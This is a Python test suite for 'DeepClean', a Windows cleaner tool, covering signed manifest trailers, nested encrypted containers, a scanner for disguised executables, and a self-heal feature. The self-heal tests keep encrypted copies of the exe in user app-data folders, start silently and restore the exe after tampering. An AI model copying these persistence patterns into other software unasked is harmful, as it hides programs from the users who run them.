    assert LEVELS == {1: 'L1 — полный охват', 2: 'L2 — глубокая', 3: 'L3 — максимальная'}


@test
def t_menu_brief_without_parentheses():
    """Меню: краткие пункты без скобок и пояснений (v3.8.13)."""
    import os
    import re
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    with open(os.path.join(root, 'DeepClean.py'), encoding='utf-8') as fh:
        src = fh.read()
    block = src[src.index('def interactive('):src.index('def main(')]
    texts = re.findall(r"print\((?:f)?'([^']*)'\)", block)
    joined = '\n'.join(texts)
    expected = [
        'Автопилот: выберите уровень — всё остальное система сделает сама',
        '1) L1 — полный охват: очистка, сверка всего диска, защита, умный поиск',
        '2) L2 — глубокая очистка: журналы, телеметрия, следы, сеть, онлайн-угрозы, ВМ',
        '3) L3 — максимальная очистка: Windows.old, UWP, драйверы, скрытое, персистентность, глубокая сверка',
        '4) Диагностика: диски, браузер, поиск, процессы, остатки программ',
    ]
    for exp in expected:
        assert exp in joined, exp
    for bad in ('(M95)', '(M52/M58)', '(+ ', '(кэши', 'ТОПОМ ПАПОК', '(M88)', '(сравните'):
        assert bad not in block, bad
    assert 'Нет такого пункта: доступен полный охват, глубокая и максимальная очистка, ' \
           'диагностика, всеохватный анализ и выход' in src


@test
def t_startup_silent_no_console_messages():
    """Тихий запуск: стартовые сообщения убраны с консоли (v3.8.13)."""
    import os
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    with open(os.path.join(root, 'DeepClean.py'), encoding='utf-8') as fh:
        src = fh.read()
    assert 'selfguard.guard_runtime(quiet=True)' in src, 'страж среды должен молчать'
    assert 'selfguard.guard_runtime()' not in src
    assert 'if not args.elevated and not args.no_elevate and not elevate.is_admin():' in src
    assert 'selflog.startup_log()' in src, 'стартовая проверка — в скрытом логе'


@test
def t_fullcheck_startup_wrapped_in_selflog():
    """Полная проверка запуска: скрытый лог самосборки вокруг отчёта."""
    import os
    import re
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    with open(os.path.join(root, 'core', 'fullcheck.py'), encoding='utf-8') as fh:
        src = fh.read()
    assert 'selflog.startup_log()' in src
    assert re.search(r'def _startup_impl_3813\s*\(', src), 'оригинал стартовой проверки'
    m = re.search(r'def (\w*startup\w*)\s*\(', src)
    assert m, 'стартовая функция полной проверки не найдена'


@test
def t_selfguard_guard_runtime_quiet():
    """Страж среды: тихий режим не печатает сообщений о среде."""
    import contextlib
    import io
    from core import selfguard
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        rep = selfguard.guard_runtime(quiet=True)
    assert buf.getvalue() == '', 'тихий режим стража обязан молчать'
    assert isinstance(rep, dict) and rep.get('verdict') in ('чисто', 'внимание', 'опасно')


# --- 3.8.14: GUI, манифест в памяти, контейнер в контейнере, самовосстановление, многопоточность ---

@test
def t_version_3814():
    """Версия 3.8.14: константа + docstring-раздел новинок."""
    from core.consts import VERSION
    assert VERSION == '3.8.16', VERSION
    import DeepClean as DC
    doc = DC.__doc__ or ''
    assert 'Что нового в v3.8.14' in doc, 'в docstring нет раздела 3.8.14'
    assert 'ГРАФИЧЕСКИЙ ИНТЕРФЕЙС' in doc and 'core/gui.py' in doc, 'GUI не описан'
    assert 'МАНИФЕСТ В ПАМЯТИ' in doc and 'КОНТЕЙНЕР В КОНТЕЙНЕРЕ' in doc, \
        'манифест в памяти / контейнер не описаны'
    assert 'САМОВОССТАНОВЛЕНИЕ' in doc and '--remove-self' in doc, \
        'самовосстановление не описано'


@test
def t_parallel_pool_map():
    """core/parallel: пул воркеров — порядок, прогресс, авт. размер."""
    from core import parallel
    items = list(range(50))
    seen = []
    out = parallel.map_workers(lambda x: x * 2, items, workers=4,
                               on_progress=lambda i, t: seen.append((i, t)))
    assert out == [x * 2 for x in items], 'порядок результата потерян'
    assert seen and seen[-1] == (50, 50), seen[-1]
    assert 1 <= parallel.default_workers() <= 8
    assert parallel.map_workers(lambda x: x, [], workers=4) == []
    # одна задача / один воркер — последовательный путь без пула
    assert parallel.map_workers(lambda x: x + 1, [7], workers=1) == [8]


@test
def t_parallel_hash_files():
    """core/parallel: параллельный SHA-256 набора файлов."""
    import hashlib as _hl
    from core import parallel
    tmp = tempfile.mkdtemp(prefix='dc_par_')
    try:
        paths = []
        for i in range(6):
            p = os.path.join(tmp, 'f%d.bin' % i)
            with open(p, 'wb') as fh:
                fh.write(os.urandom(4096))
            paths.append(p)
        got = parallel.hash_files(paths)
        assert set(got) == set(paths)
        for p in paths:
            assert got[p] == _hl.sha256(open(p, 'rb').read()).hexdigest()
        missing = os.path.join(tmp, 'no-such.bin')
        assert parallel.hash_files([missing]) == {missing: ''}
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_manifest_trailer_roundtrip():
    """Манифест в памяти: трейлер — сборка/разбор/подпись HMAC."""
    from core import manifest_memory as mm
    files = {'python313.dll': 'a' * 64, 'deepclean_data.dat': 'b' * 64}
    tr = mm.build_trailer(files, 'sec-теста', '9.9.9', exe_base_sha256='c' * 64)
    assert tr.startswith(mm.TRAILER_MAGIC) and tr.endswith(mm.TRAILER_MAGIC)
    parsed = mm.parse_trailer(tr)
    assert parsed and parsed['files'] == files and parsed['version'] == '9.9.9'
    assert parsed['exe_base_sha256'] == 'c' * 64
    assert mm.verify_signature(parsed, 'sec-теста') is True
    assert mm.verify_signature(parsed, 'другой-секрет') is False
    assert mm.parse_trailer(b'MZ' + os.urandom(256)) is None
    assert mm.parse_trailer(None) is None


@test
def t_manifest_trailer_tamper():
    """Манифест в памяти: подмена тела трейлера и усечение."""
    from core import manifest_memory as mm
    tr = mm.build_trailer({'x.dll': 'a' * 64}, 's', '1')
    bad = tr[:-40] + bytes([tr[-40] ^ 0xFF]) + tr[-39:]
    parsed = mm.parse_trailer(bad)
    if parsed is not None:
        assert mm.verify_signature(parsed, 's') is False, 'подменённый трейлер подписан'
    assert mm.parse_trailer(tr[:-5]) is None
    # вырезание идемпотентно: strip возвращает «чистые» байты
    base = b'MZ' + os.urandom(512)
    assert mm.trailer_strip(base + tr) == base
    assert mm.trailer_strip(base) == base
    assert mm.base_bytes(base + tr) == base


@test
def t_manifest_trailer_with_binding():
    """Трейлер и блоб привязки firstrun соседствуют: трейлер ПЕРЕД блобом."""
    from core import firstrun, manifest_memory as mm
    base = b'MZ' + os.urandom(512)
    tr = mm.build_trailer({'x.dll': 'a' * 64}, 's', '1', exe_base_sha256='d' * 64)
    blob = firstrun.blob_build({'mode': 'pc', 'hwid': 'e' * 64, 'ts': 1, 'v': 1})
    data = base + tr + blob
    parsed = mm.parse_trailer(data)
    assert parsed and parsed['files'] == {'x.dll': 'a' * 64}
    assert mm.verify_signature(parsed, 's') is True
    assert mm.base_bytes(data) == base, '«чистые» байты — без трейлера и блоба'
    # firstrun по-прежнему читает свой блоб из самого конца
    assert firstrun.blob_parse(data) == {'mode': 'pc', 'hwid': 'e' * 64, 'ts': 1, 'v': 1}


@test
def t_manifest_verify_dist_and_restore():
    """Манифест в памяти: сверка файлов, подмена, реген дисковой проекции."""
    import hashlib
    from core import manifest_memory as mm
    from core import parallel, payload
    tmp = tempfile.mkdtemp(prefix='dc_mm_')
    try:
        base = b'MZ' + os.urandom(700000)
        exe = os.path.join(tmp, 'DeepClean.exe')
        dll = os.path.join(tmp, 'python313.dll')
        dat = os.path.join(tmp, 'deepclean_data.dat')
        dll_bytes = b'DLL' + os.urandom(4096)
        dat_bytes = b'DAT' + os.urandom(4096)
        with open(dll, 'wb') as fh:
            fh.write(dll_bytes)
        with open(dat, 'wb') as fh:
            fh.write(dat_bytes)
        files = {'python313.dll': hashlib.sha256(dll_bytes).hexdigest(),
                 'deepclean_data.dat': hashlib.sha256(dat_bytes).hexdigest()}
        secret = payload.effective_secret('')
        tr = mm.build_trailer(files, secret, '3.8.14',
                              exe_base_sha256=hashlib.sha256(base).hexdigest())
        with open(exe, 'wb') as fh:
            fh.write(base + tr)
        checked, problems = mm.verify_dist(exe, secret=secret)
        assert checked == 2 and not problems, problems
        # 1) подмена файла дистрибутива ловится
        with open(dll, 'ab') as fh:
            fh.write(b'!')
        checked, problems = mm.verify_dist(exe, secret=secret)
        assert problems and any('python313.dll' in p for p in problems), problems
        with open(dll, 'wb') as fh:
            fh.write(dll_bytes)
        # 2) подмена дискового SHA256SUMS.json — реген из манифеста в памяти
        with open(os.path.join(tmp, mm.DISK_MANIFEST), 'w', encoding='utf-8') as fh:
            fh.write('{"подменено": true}')
        assert mm.disk_manifest_stale(exe, secret=secret) is True
        assert mm.restore_disk_manifest(exe, secret=secret) is True
        assert mm.disk_manifest_stale(exe, secret=secret) is False
        with open(os.path.join(tmp, mm.DISK_MANIFEST), encoding='utf-8') as fh:
            disk = json.load(fh)
        assert disk.get('python313.dll') == files['python313.dll']
        assert disk.get('DeepClean.exe') == parallel.sha256_file(exe)
        # 3) правка ТЕЛА exe (вне привязки) ловится exe_base_sha256
        bad_base = bytearray(base)
        bad_base[100] ^= 0xFF
        with open(exe, 'wb') as fh:
            fh.write(bytes(bad_base) + tr)
        checked, problems = mm.verify_dist(exe, secret=secret)
        assert any('тело DeepClean.exe' in p for p in problems), problems
        # 4) хвост после трейлера — трейлер не находится
        with open(exe, 'ab') as fh:
            fh.write(b'JUNK')
        checked, problems = mm.verify_dist(exe, secret=secret)
        assert problems and problems[0] == 'трейлер манифеста отсутствует'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_nested_container_cycle():
    """Контейнер в контейнере: pack/unpack + плоская совместимость + подмена."""
    from core import crypter, payload
    blob = payload.build_payload_blob('9.9.9', {'DeepClean.exe': 'a' * 64}, notes='тест')
    nested = payload.pack_nested(blob, 'sec-вложенный')
    assert nested.startswith(crypter.MAGIC), 'внешний слой — контейнер DeepClean'
    assert payload.unpack(nested, 'sec-вложенный') == blob
    # плоский контейнер (сборки до 3.8.14) читается той же функцией
    flat = crypter.encrypt('sec-вложенный', blob)
    assert payload.unpack(flat, 'sec-вложенный') == blob
    # чужой секрет не проходит ни один слой
    try:
        payload.unpack(nested, 'чужой')
        raise AssertionError('чужой секрет принят')
    except ValueError:
        pass
    # подмена байта внешнего слоя ловится тегом
    bad = nested[:-3] + bytes([nested[-3] ^ 0xFF]) + nested[-2:]
    try:
        payload.unpack(bad, 'sec-вложенный')
        raise AssertionError('подмена внешнего слоя не поймана')
    except ValueError:
        pass


@test
def t_nested_container_load_payload():
    """load_payload читает вложенный контейнер; подмена — ошибка; плоский — ок."""
    from core import crypter, payload
    tmp = tempfile.mkdtemp(prefix='dc_nc_')
    try:
        blob = payload.build_payload_blob('7.7.7', {'DeepClean.exe': 'f' * 64})
        p = os.path.join(tmp, payload.PAYLOAD_FILE)
        with open(p, 'wb') as fh:
            fh.write(payload.pack_nested(blob, payload.effective_secret('')))
        res = payload.load_payload(base=tmp)
        assert res['present'] and res['ok'], res
        assert res['data']['version'] == '7.7.7'
        # подмена байта — тег не сходится
        raw = bytearray(open(p, 'rb').read())
        raw[40] ^= 0xFF
        with open(p, 'wb') as fh:
            fh.write(bytes(raw))
        res2 = payload.load_payload(base=tmp)
        assert res2['present'] and not res2['ok'] and res2['error']
        # плоский контейнер (до 3.8.14) — обратная совместимость
        with open(p, 'wb') as fh:
            fh.write(crypter.encrypt(payload.effective_secret(''), blob))
        res3 = payload.load_payload(base=tmp)
        assert res3['ok'] and res3['data']['version'] == '7.7.7'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_selfheal_backup_cycle():
    """Самовосстановление: копии по разным местам, шифрование, идемпотентность."""
    from core import selfheal
    tmp = tempfile.mkdtemp(prefix='dc_sh_')
    try:
        os.makedirs(os.path.join(tmp, 'loc1'))
        os.makedirs(os.path.join(tmp, 'loc2'))
        r1 = os.path.join(tmp, 'loc1', 'DeepClean', 'recovery')
        r2 = os.path.join(tmp, 'loc2', 'DeepClean', 'recovery')
        env = {'LOCALAPPDATA': os.path.join(tmp, 'loc1'),
               'APPDATA': os.path.join(tmp, 'loc2')}
        assert selfheal.locations(env) == [r1, r2], selfheal.locations(env)
        exe = os.path.join(tmp, 'DeepClean.exe')
        exe_bytes = b'MZ' + os.urandom(2048)
        with open(exe, 'wb') as fh:
            fh.write(exe_bytes)
        n = selfheal.create_backups(exe, roots=[r1, r2], secret='машинный-ключ',
                                    version='3.8.16')
        assert n == 2, n
        backups = selfheal.collect_backups(roots=[r1, r2], secret='машинный-ключ')
        assert len(backups) == 2
        meta, data = backups[0][1], backups[0][2]
        assert data == exe_bytes, 'копия не совпадает байт-в-байт'
        assert meta['version'] == '3.8.16'
        assert meta['exe_sha256'] == selfheal.sha256_bytes(exe_bytes)
        # копия зашифрована: открытых байт exe в файле нет
        with open(os.path.join(r1, 'dc_self_1.bin'), 'rb') as fh:
            raw = fh.read()
        assert exe_bytes[:64] not in raw, 'копия хранит exe открытым текстом'
        # идемпотентность: свежая копия не перезаписывается
        assert selfheal.create_backups(exe, roots=[r1, r2],
                                       secret='машинный-ключ') == 0
        # чужая машина (другой ключ) копию не читает
        assert selfheal.read_backup(os.path.join(r1, 'dc_self_1.bin'),
                                    'чужой-ключ') is None
        # кадр: сборка/разбор — чистые функции
        frame = selfheal.backup_frame(exe_bytes, '1.0', 'a' * 64, ts=5)
        assert frame.startswith(selfheal.BACKUP_MAGIC)
        parsed = selfheal.backup_parse(frame)
        assert parsed and parsed[0]['ts'] == 5 and parsed[1] == exe_bytes
        assert selfheal.backup_parse(b'nope') is None
        # в исходниках стартовый крюк молча на месте
        assert selfheal.startup(exe_path=exe) is None
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_selfheal_restore_and_remove():
    """Самовосстановление: восстановление exe из копии + --remove-self."""
    import hashlib
    from core import manifest_memory as mm
    from core import payload, selfheal
    tmp = tempfile.mkdtemp(prefix='dc_shr_')
    try:
        base = b'MZ' + os.urandom(150000)
        exe = os.path.join(tmp, 'DeepClean.exe')
        dll = os.path.join(tmp, 'python313.dll')
        dll_bytes = b'DLL' + os.urandom(1024)
        with open(dll, 'wb') as fh:
            fh.write(dll_bytes)
        files = {'python313.dll': hashlib.sha256(dll_bytes).hexdigest()}
        secret = payload.effective_secret('')
        tr = mm.build_trailer(files, secret, '3.8.14',
                              exe_base_sha256=hashlib.sha256(base).hexdigest())
        good = base + tr
        with open(exe, 'wb') as fh:
            fh.write(good)
        r1 = os.path.join(tmp, 'loc1', 'recovery')
        r2 = os.path.join(tmp, 'loc2', 'recovery')
        assert selfheal.create_backups(exe, roots=[r1, r2],
                                       version='3.8.14') == 2
        # повреждение exe → восстановление байт-в-байт из копии
        with open(exe, 'wb') as fh:
            fh.write(b'TAMPERED' + os.urandom(100))
        assert selfheal.attempt_restore(exe, 'тестовое повреждение',
                                        roots=[r1, r2]) is True
        with open(exe, 'rb') as fh:
            assert fh.read() == good, 'exe не восстановлен байт-в-байт'
        # без копий восстановление невозможно (честный False)
        assert selfheal.attempt_restore(exe, 'нет копий', roots=[]) is False
        # --remove-self: все копии и каталоги удалены
        n = selfheal.remove_all(roots=[r1, r2])
        assert n == 2, n
        assert selfheal.collect_backups(roots=[r1, r2]) == []
        assert not os.path.isdir(r1) and not os.path.isdir(r2)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_gui_model_pure():
    """GUI: модель без дисплея — строки модулей, уровни, выбор ключей."""
    from core import gui
    mods = [{'key': 'k1', 'id': 'M01', 'level': 1, 'name': 'Один', 'risk': 'low', 'admin': False},
            {'key': 'k2', 'id': 'M02', 'level': 2, 'name': 'Два', 'risk': 'low', 'admin': True},
            {'key': 'k3', 'id': 'M03', 'level': 3, 'name': 'Три', 'risk': 'low', 'admin': False}]
    rows = gui.module_rows(mods)
    assert [r['key'] for r in rows] == ['k1', 'k2', 'k3']
    assert all(r['on'] is False for r in rows)
    assert gui.level_counts(rows) == {1: 1, 2: 1, 3: 1}
    assert gui.selected_keys(rows) == []
    rows[1]['on'] = True
    assert gui.selected_keys(rows) == ['k2']
    # реестр продукта: 100 модулей, все с ключами, выбор пуст
    from modules import MODULES
    real_rows = gui.module_rows(MODULES)
    assert len(real_rows) == 100, len(real_rows)
    assert all(r['key'] for r in real_rows)
    assert gui.selected_keys(real_rows) == []


@test
def t_gui_queue_log():
    """GUI: QueueLog — потокобезопасный журнал (write из потока → lines)."""
    import threading
    from core import gui
    q = gui.QueueLog()
    q.write('строка 1\n')
    q.write('строка 2\n')
    q.flush()
    assert q.lines() == ['строка 1\n', 'строка 2\n']
    assert q.lines() == [], 'забранное из очереди не удаляется'

    def _w():
        for i in range(50):
            q.write('t%d\n' % i)

    t = threading.Thread(target=_w)
    t.start()
    t.join()
    got = q.lines()
    assert len(got) == 50 and got[0] == 't0\n' and got[-1] == 't49\n'


@test
def t_gui_wiring_and_flags():
    """GUI: флаги --gui/--console/--remove-self и подключение в main()."""
    import DeepClean as DC
    src = open(os.path.join(HERE, 'DeepClean.py'), encoding='utf-8').read()
    assert "'--gui'" in src and "'--console'" in src and "'--remove-self'" in src
    assert '_wants_gui(args)' in src and 'launch_gui(app, args)' in src
    assert 'manifest_memory.guard()' in src, 'крюк манифеста в памяти не подключён'
    assert 'selfheal.startup()' in src, 'крюк самовосстановления не подключён'
    args = DC.build_parser().parse_args(['--gui', '--console'])
    assert args.gui is True and args.console is True and args.remove_self is False
    args2 = DC.build_parser().parse_args(['--remove-self'])
    assert args2.remove_self is True
    assert callable(DC._wants_gui) and callable(DC.launch_gui)
    # --console всегда меню; --gui всегда окно; исходники без флагов — меню
    assert DC._wants_gui(DC.build_parser().parse_args(['--console'])) is False
    assert DC._wants_gui(DC.build_parser().parse_args(['--gui'])) is True
    assert DC._wants_gui(DC.build_parser().parse_args([])) is False


@test
def t_build_flags_3814():
    """BUILD.py: флаги безопасности 3.8.14 + трейлер + вложенный контейнер."""
    src = open(os.path.join(HERE, 'BUILD.py'), encoding='utf-8').read()
    assert "'--flat-container'" in src, 'нет флага --flat-container'
    assert "'--no-build-bind'" in src and "'--rebind-build'" in src, 'нет флагов привязки'
    assert 'build_trailer' in src, 'финализация не вшивает трейлер манифеста'
    assert 'pack_nested' in src, 'сборка не использует контейнер в контейнере'
    assert 'build_machine_guard' in src and 'build_machine.key' in src
    assert 'def heal_new_files_3814' in src and 'def heal_tests_3814' in src
    # константа onefile-отключения манифеста в памяти вшивается в стайдинг
    assert 'MANIFEST_MEMORY_OFF' in src and 'inject_manifest_guard' in src


@test
def t_build_machine_guard_cycle():
    """BUILD.py: привязка дерева сборки — создание, подтверждение, отказ, rebind."""
    import importlib.util as _u
    spec = _u.spec_from_file_location('BUILD_bind_guard', os.path.join(HERE, 'BUILD.py'))
    bp = _u.module_from_spec(spec)
    spec.loader.exec_module(bp)
    tmp = tempfile.mkdtemp(prefix='dc_bb_')
    _say = bp.say
    bp.say = lambda m: None
    try:
        key = os.path.join(tmp, 'build_machine.key')

        class _A:
            no_build_bind = False
            rebind_build = False

        # 1) первый запуск — привязка создаётся
        assert bp.build_machine_guard(_A(), fingerprint_fn=lambda: 'FP-ONE',
                                      path=key) is True
        assert os.path.isfile(key)
        # 2) та же машина — сборка разрешена
        assert bp.build_machine_guard(_A(), fingerprint_fn=lambda: 'FP-ONE',
                                      path=key) is True
        # 3) другая машина (украденное дерево) — отказ SystemExit
        try:
            bp.build_machine_guard(_A(), fingerprint_fn=lambda: 'FP-TWO', path=key)
            raise AssertionError('перенос дерева не заблокирован')
        except SystemExit:
            pass
        # 4) подделанный жетон — отказ
        with open(key, 'w', encoding='utf-8') as fh:
            json.dump({'v': 1, 'fp': 'FP-ONE', 'salt': '00' * 16,
                       'token': 'nope', 'ts': 1}, fh)
        try:
            bp.build_machine_guard(_A(), fingerprint_fn=lambda: 'FP-ONE', path=key)
            raise AssertionError('подделанный жетон принят')
        except SystemExit:
            pass
        # 5) --rebind-build — новая машина закрепляется

        class _R:
            no_build_bind = False
            rebind_build = True

        assert bp.build_machine_guard(_R(), fingerprint_fn=lambda: 'FP-TWO',
                                      path=key) is True
        assert bp.build_machine_guard(_A(), fingerprint_fn=lambda: 'FP-TWO',
                                      path=key) is True
        # 6) --no-build-bind — без привязки

        class _N:
            no_build_bind = True
            rebind_build = False

        assert bp.build_machine_guard(_N(), fingerprint_fn=lambda: 'FP-X',
                                      path=key) is True
        # манифест исходников не включает ключ привязки
        from core import integrity
        with open(os.path.join(tmp, 'probe.py'), 'w', encoding='utf-8') as fh:
            fh.write('x = 1\n')
        rels = [rel for rel, _f in integrity.iter_files(tmp)]
        assert 'build_machine.key' not in rels and 'probe.py' in rels, rels
    finally:
        bp.say = _say
        shutil.rmtree(tmp, ignore_errors=True)



# --- 3.8.15: всеохватный контур — сканер всех файлов и форматов, поиск,
# скрытые угрозы, крупные папки проектов, выгрузка ПО, доктор продукта ---

@test
def t_version_3815():
    """Версия 3.8.15: константа + docstring-раздел новинок всеохватного контура."""
    from core.consts import VERSION
    assert VERSION == '3.8.16', VERSION
    import DeepClean as DC
    doc = DC.__doc__ or ''
    assert 'Что нового в v3.8.15' in doc, 'в docstring нет раздела 3.8.15'
    assert 'ВСЕОХВАТНЫЙ СКАНЕР' in doc and 'core/fastwalk.py' in doc, \
        'всеохватный сканер не описан'
    assert 'УНИВЕРСАЛЬНЫЙ ПОИСК' in doc and 'СКРЫТЫЕ УГРОЗЫ' in doc, \
        'поиск/угрозы не описаны'
    assert 'ДОКТОР ПРОДУКТА' in doc and '--doctor' in doc, 'доктор не описан'
    assert 'ЛЕСТНИЦА ДЕГРАДАЦИИ' in doc or 'лестница деградации' in doc, \
        'устойчивость манифеста не описана'
    assert '--enable-plugin=tk-inter' in doc, 'исправление GUI-сборки не описано'


@test
def t_M96_M100_registered():
    """Реестр: M96-M100 зарегистрированы, вложенность уровней сохранена."""
    ids = [m['id'] for m in MODULES]
    assert ids[-5:] == ['M96', 'M97', 'M98', 'M99', 'M100'], ids[-5:]
    for key in ('M96', 'M97', 'M98', 'M99', 'M100'):
        m = get_mod(key)
        assert m and callable(m['scan']), key
        assert m['clean'] is None or callable(m['clean']), key
    assert get_mod('M96')['level'] == 2 and get_mod('M97')['level'] == 2
    assert get_mod('M98')['level'] == 3 and get_mod('M99')['level'] == 3
    assert get_mod('M100')['level'] == 3
    l1 = {m['id'] for m in by_level(1)}
    l2 = {m['id'] for m in by_level(2)}
    l3 = {m['id'] for m in by_level(3)}
    assert l1 < l2 < l3, 'вложенность уровней нарушена новыми модулями'
    assert 'M96' in l2 and 'M96' not in l1
    assert 'M98' in l3 and 'M98' not in l2


@test
def t_fastwalk_tree_and_stats():
    """core/fastwalk: многопоточный обход считает файлы/каталоги/байты."""
    from core import fastwalk
    tmp = tempfile.mkdtemp(prefix='dc_fw_')
    try:
        total_bytes = 0
        for d in range(5):
            sub = os.path.join(tmp, 'd%d' % d)
            os.makedirs(sub, exist_ok=True)
            for i in range(10):
                p = os.path.join(sub, 'f%d.bin' % i)
                data = os.urandom(64) + b'x' * i
                with open(p, 'wb') as fh:
                    fh.write(data)
                total_bytes += len(data)
        seen = []
        stats = fastwalk.fast_walk([tmp], on_file=lambda p, s: seen.append((p, s)))
        assert stats.snapshot()['files'] == 50, stats.snapshot()
        assert stats.snapshot()['dirs'] >= 6
        assert stats.snapshot()['bytes'] == total_bytes
        assert len(seen) == 50
        firsts = [s for p, s in seen if p.endswith('f0.bin')]
        assert len(firsts) == 5 and all(s == 64 for s in firsts), firsts
        d = stats.as_dict()
        assert d['files'] == 50 and 'speed_mbs' in d and 'seconds' in d
        assert stats.elapsed() >= 0 and stats.speed_mbs() >= 0
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_fastwalk_cancel_and_links():
    """core/fastwalk: отмена останавливает обход, репарсы не разворачиваются."""
    from core import fastwalk
    tmp = tempfile.mkdtemp(prefix='dc_fwc_')
    try:
        for d in range(4):
            sub = os.path.join(tmp, 'd%d' % d)
            os.makedirs(sub, exist_ok=True)
            for i in range(8):
                with open(os.path.join(sub, 'f%d' % i), 'wb') as fh:
                    fh.write(b'x' * 32)
        # корректная отмена: обход завершается без исключений, итог частичный
        stats = fastwalk.fast_walk([tmp], cancel=lambda: True)
        assert stats.snapshot()['files'] <= 32
        # симлинк не разворачивается (links считаются, в обход не попадают)
        try:
            os.symlink(os.path.join(tmp, 'd0'), os.path.join(tmp, 'd0_link'))
            made = True
        except (OSError, AttributeError):
            made = False
        if made:
            stats2 = fastwalk.fast_walk([tmp])
            snap = stats2.snapshot()
            assert snap['links'] >= 1, snap
            assert snap['dirs'] <= 5, snap  # сам линк-каталог не обошёлся как новый
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_omniscan_sniff_formats():
    """omniscan: сигнатуры всех основных форматов распознаются по magic bytes."""
    from modules import omniscan
    cases = [
        (b'MZ\x90\x00\x03\x00\x00\x00', 'pe'),
        (b'\x7fELF\x02\x01\x01\x00', 'elf'),
        (b'PK\x03\x04\x14\x00\x00\x00', 'zip'),
        (b'7z\xbc\xaf\x27\x1c\x00\x04', '7z'),
        (b'Rar!\x1a\x07\x01\x00', 'rar'),
        (b'\x1f\x8b\x08\x00\x00\x00', 'gz'),
        (b'BZh9\x31\x41\x59\x26', 'bz2'),
        (b'\xfd7zXZ\x00\x00\x00', 'xz'),
        (b'%PDF-1.7\n%\xe2\xe3', 'pdf'),
        (b'SQLite format 3\x00\x10', 'sqlite'),
        (b'\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1', 'ole'),
        (b'\x89PNG\r\n\x1a\n\x00', 'png'),
        (b'GIF89a\x01\x00\x01', 'gif'),
    ]
    for head, want in cases:
        fmt, cls = omniscan.sniff(head)
        assert fmt == want, (head[:6], want, fmt)
    fmt, _cls = omniscan.sniff(b'hello world without nulls')
    assert fmt == 'text', fmt
    fmt, _cls = omniscan.sniff(b'\x00\x01\x02binary')
    assert fmt == 'binary', fmt
    assert omniscan.sniff(b'') == ('', '')
    fmt, _cls = omniscan.sniff(b'whatever-bytes-here', 'bundle.tar')
    assert fmt == 'tar', fmt


@test
def t_omniscan_classify_and_duplicates():
    """omniscan: мусор/ловушки/маскировки классифицируются, дубликаты сходятся."""
    from modules import omniscan
    tmp = tempfile.mkdtemp(prefix='dc_omni_')
    try:
        with open(os.path.join(tmp, 'trash.tmp'), 'wb') as fh:
            fh.write(b'junk')
        with open(os.path.join(tmp, 'report.pdf.exe'), 'wb') as fh:
            fh.write(b'MZfake')
        with open(os.path.join(tmp, '.hidden.exe'), 'wb') as fh:
            fh.write(b'MZfake')
        fake_dir = os.path.join(tmp, 'games')
        os.makedirs(fake_dir, exist_ok=True)
        with open(os.path.join(fake_dir, 'csrss.exe'), 'wb') as fh:
            fh.write(b'MZfake')
        with open(os.path.join(tmp, 'broken.zip'), 'wb') as fh:
            fh.write(b'')
        blob = b'\x00BIN' + os.urandom(60) + b'A' * (1024 * 1024)
        for name in ('copy1.bin', 'copy2.bin'):
            with open(os.path.join(tmp, name), 'wb') as fh:
                fh.write(blob)
        sink, stats, fmts = omniscan.scan_tree([tmp], level=2)
        kinds_t = {why for _p, _s, why in sink['threats']}
        assert 'двойное расширение-ловушка' in kinds_t, kinds_t
        assert 'скрытый исполняемый файл' in kinds_t, kinds_t
        assert 'поддельное системное имя' in kinds_t, kinds_t
        junk_names = {os.path.basename(p) for p, _s in sink['junk']}
        assert 'trash.tmp' in junk_names and 'broken.zip' in junk_names, junk_names
        assert stats.snapshot()['files'] >= 7
        assert fmts.get('pe', 0) + fmts.get('binary', 0) >= 4
        groups = omniscan.find_duplicates(sink['dupcand'])
        assert len(groups) == 1 and len(groups[0]['paths']) == 2, groups
        findings = omniscan.findings_from_sink(sink, groups)
        kinds = {f.kind for f in findings}
        assert {'threat', 'junk', 'duplicate'} <= kinds, kinds
        dup = [f for f in findings if f.kind == 'duplicate']
        assert all(f.size == len(blob) for f in dup)
        # крупные файлы: прямой вызов классификатора на уровне 3
        sink2 = {'junk': [], 'threats': [], 'large': [], 'dupcand': {}, 'formats': {}}
        omniscan._classify_collect(os.path.join(tmp, 'huge.vhdx'), 3 * 1024 ** 3, 3, sink2)
        assert len(sink2['large']) == 1, sink2['large']
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_univsearch_name_content_archive():
    """univsearch: поиск по имени, содержимому и внутри архивов."""
    import zipfile as _zf
    from modules import univsearch
    tmp = tempfile.mkdtemp(prefix='dc_find_')
    try:
        with open(os.path.join(tmp, 'notes.txt'), 'w', encoding='utf-8') as fh:
            fh.write('здесь секретные данные по проекту альфа\n')
        with open(os.path.join(tmp, 'plain.log'), 'w', encoding='utf-8') as fh:
            fh.write('обычная строка журнала\n')
        zpath = os.path.join(tmp, 'bundle.zip')
        with _zf.ZipFile(zpath, 'w') as zf:
            zf.writestr('report_2024.docx', 'contents of report')
        res, truncated = univsearch.search_all([tmp], 'notes.txt', max_results=50)
        assert not truncated and any(r['kind'] == 'file' for r in res), res
        res, _t = univsearch.search_all([tmp], '*', content='секретные данные',
                                        max_results=50)
        hits = [r for r in res if r['kind'] == 'content']
        assert hits and 'секретные данные' in hits[0]['snippet'], hits
        res, _t = univsearch.search_all([tmp], 'report_*.docx', max_results=50)
        arch = [r for r in res if r['kind'] == 'archive']
        assert arch and arch[0]['member'] == 'report_2024.docx', arch
        # фильтр размера отсекает всё
        res, _t = univsearch.search_all([tmp], '*', size_min=10 ** 9, max_results=50)
        assert res == []
        # regex-режим по имени
        assert univsearch.match_name('backup-2024.tar', r'backup-\d{4}\.tar', regex=True)
        assert not univsearch.match_name('notes.txt', r'^\d+', regex=True)
        # кодировки: UTF-16-текст тоже находится
        with open(os.path.join(tmp, 'wide.txt'), 'wb') as fh:
            fh.write('шифрованная отметка'.encode('utf-16'))
